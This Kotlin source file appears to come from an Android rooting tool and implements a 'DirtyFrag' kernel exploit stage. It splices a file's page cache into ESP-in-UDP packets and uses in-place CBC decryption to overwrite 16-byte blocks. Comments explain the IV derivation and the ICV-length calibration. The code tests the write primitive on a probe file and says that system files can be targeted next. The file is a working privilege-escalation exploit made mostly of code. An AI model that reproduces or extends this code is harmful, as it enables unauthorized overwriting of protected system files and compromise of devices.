package cn.nanoturtle.rootmys9280.manager.rootmy.dirtyfrag

import android.content.Context
import android.util.Log
import java.io.File
import java.security.SecureRandom

/**
 * DirtyFrag engine (native implementation)—implementation stage 3: block rewrite.
 *
 * ## Relationship to the original Kotlin approach
 *
 * Earlier versions used Android's `IpSecManager` to create the SA and manually assemble and
 * send packets. This approach **does not work**: IpSecManager manages the SPI / `alg_trunc_len` /
 * encapsulation ports and does not expose them for reading. Testing produced only
 * `XfrmInNoStates` (no SA found for the SPI) and `XfrmInStateProtoError` (SA found but ICV mismatch).
 * DirtyFrag needs to **specify every SA field itself**, so it now uses native code (see cpp/).
 *
 * ## Packet and IV
 *
 * ```
 * [ SPI(4) | Seq(4) | IV(16) | ciphertext(16) | ICV(icv_len) ]
 * ```
 * The ciphertext is the target file's **page cache itself** (attached directly to a pipe by
 * `splice`, without a userspace buffer). ESP CBC decryption is
 * `plaintext = AES_DEC(key, C_old) XOR IV`, so derive
 * `IV = AES_DEC(key, C_old) XOR C_new`; the decrypted result is the content to write.
 *
 * ## Why ICV length must be calibrated
 *
 * `crypto_authenc_decrypt()` verifies the ICV before decryption. HMAC input length is
 * `assoclen + cryptlen - authsize` = `skb->len - authsize`. For this packet layout,
 * `skb->len = 40 + A`, so **the HMAC input is always ESP header (8) + IV (16) + ciphertext
 * (16) = 40 bytes**, regardless of authsize. Success depends only on **the number of ICV bytes
 * A appended to the packet matching the SA's actual kernel authsize**. Whether `alg_trunc_len`
 * reaches the kernel and the default xfrm truncation depend on the device/kernel version,
 * so they cannot be guessed and each candidate must be tested.
 *
 * If no candidate matches, the kernel silently drops the packet (`XfrmInStateProtoError` +1),
 * with no other system side effects.
 */
object NativeDirtyFrag {

    private const val TAG = "NativeDirtyFrag"

    /** Standard ESP-in-UDP port (RFC 3948 NAT-T). */
    private const val ENC_PORT = 4500

    /** Sender port, kept distinct from the SA encapsulation port so the kernel can distinguish directions. */
    private const val SENDER_PORT = 4501

    /** Test SPI base; increment on each attempt to avoid conflicts with a leftover SA. */
    private const val SPI_BASE = 0x44460000

    /** Candidate ICV lengths (bytes) and descriptions; this is also the attempt order. */
    private val ICV_CANDIDATES = listOf(
        16 to "Default 128-bit truncation (most common)",
        32 to "Untruncated HMAC-SHA256, all 32 bytes",
        0 to "No ICV appended",
        12 to "96bit",
        20 to "160bit",
        24 to "192bit",
    )

    data class Result(
        val ok: Boolean,
        val detail: String,
        val log: List<String>,
        /** Calibrated ICV length; -1 if no candidate matched. */
        val icvLen: Int = -1,
    )

    /**
     * Verify the primitive by performing an actual 16-byte block rewrite on a test file
     * that is **readable and writable by this app**.
     *
     * This is the implementation milestone: before this, all operations run with app
     * permissions and cannot harm the system if they fail. Passing proves that "a page-cache
     * page really entered the skb and was rewritten by in-place decryption"; only then can
     * system files be targeted.
     */
    fun verifyPrimitive(context: Context): Result {
        val log = ArrayList<String>()
        fun step(s: String) {
            Log.i(TAG, s)
            log += s
        }

        DirtyFragNative.probe()?.let { why ->
            return Result(false, "Native call unavailable: $why", log)
        }

        val probe = File(context.filesDir, "dfr-probe.bin")
        val rng = SecureRandom()
        val aesKey = ByteArray(32).also { rng.nextBytes(it) }
        val authKey = ByteArray(32).also { rng.nextBytes(it) }

        var encapFd = -1
        var sendFd = -1
        try {
            // 1) Create a 64-byte test file with fixed content for easy visual inspection.
            val orig = ByteArray(64) { (0xA0 + it).toByte() }
            probe.outputStream().use { it.write(orig) }
            step("1. Test file ready: ${probe.absolutePath} (${orig.size} B)")

            // 2) Receiver: bind to ENC_PORT and declare UDP_ENCAP=ESPINUDP.
            encapFd = DirtyFragNative.nativeOpenEncapSocket(ENC_PORT)
            if (encapFd < 0) {
                return Result(false, "Failed to open encapsulation socket ${DirtyFragNative.describe(encapFd)}", log)
            }
            step("2. Encapsulation socket ready: fd=$encapFd port=$ENC_PORT")

            // 3) Sender: bind to SENDER_PORT and connect to ENC_PORT.
            sendFd = DirtyFragNative.nativeOpenSenderSocket(SENDER_PORT, ENC_PORT)
            if (sendFd < 0) {
                return Result(false, "Failed to open send socket ${DirtyFragNative.describe(sendFd)}", log)
            }
            step("3. Send socket ready: fd=$sendFd $SENDER_PORT -> $ENC_PORT")

            // 4) Try each ICV length candidate: create SA -> rewrite -> read back and compare.
            var spi = SPI_BASE
            var seq = 1
            for ((icvLen, why) in ICV_CANDIDATES) {
                val initRc = DirtyFragNative.nativeInit(aesKey, authKey, icvLen * 8)
                if (initRc != 0) {
                    step("  ICV=$icvLen initialization failed ${DirtyFragNative.describe(initRc)}")
                    continue
                }

                spi += 1
                val saRc = DirtyFragNative.nativeSaAdd(spi, ENC_PORT)
                if (saRc != 0) {
                    step("  ICV=$icvLen failed to create SA ${DirtyFragNative.describe(saRc)}")
                    continue
                }

                // Reset the file content each time so native code reads orig as C_old.
                probe.outputStream().use { it.write(orig) }
                val desired = ByteArray(16) { (0xC0 + icvLen).toByte() }

                val wrc = DirtyFragNative.nativeWriteBlock16(
                    sendFd, probe.absolutePath, 0L, spi, seq++, desired, icvLen,
                )

                val back = ByteArray(16)
                File(probe.absolutePath).inputStream().use { it.read(back) }

                when {
                    wrc != 0 ->
                        step("  ICV=$icvLen ($why): failed to send packet ${DirtyFragNative.describe(wrc)}")
                    back.contentEquals(desired) -> {
                        step("  ICV=$icvLen ($why): ✔ Match—the test file was rewritten")
                        step("★ Primitive works: page cache entered the skb and was decrypted in place")
                        DirtyFragNative.nativeSaDel(spi)
                        return Result(true, "Block rewrite succeeded (ICV=$icvLen bytes)", log, icvLen)
                    }
                    back.contentEquals(orig) ->
                        step("  ICV=$icvLen ($why): no match (packet dropped by kernel; file unchanged)")
                    else ->
                        step(
                            "  ICV=$icvLen ($why): file changed but content did not match -> " +
                                back.take(4).joinToString("") { "%02x".format(it) }
                        )
                }
                DirtyFragNative.nativeSaDel(spi)
            }

            step("✗ No ICV candidate matched: the DirtyFrag primitive is unreachable on this kernel")
            return Result(false, "Primitive unreachable (no ICV candidate matched)", log)
        } catch (t: Throwable) {
            step("✗ Error: ${t.javaClass.simpleName}: ${t.message}")
            return Result(false, "${t.javaClass.simpleName}: ${t.message}", log)
        } finally {
            runCatching { if (encapFd >= 0) DirtyFragNative.nativeClose(encapFd) }
            runCatching { if (sendFd >= 0) DirtyFragNative.nativeClose(sendFd) }
            runCatching { probe.delete() }
        }
    }
}
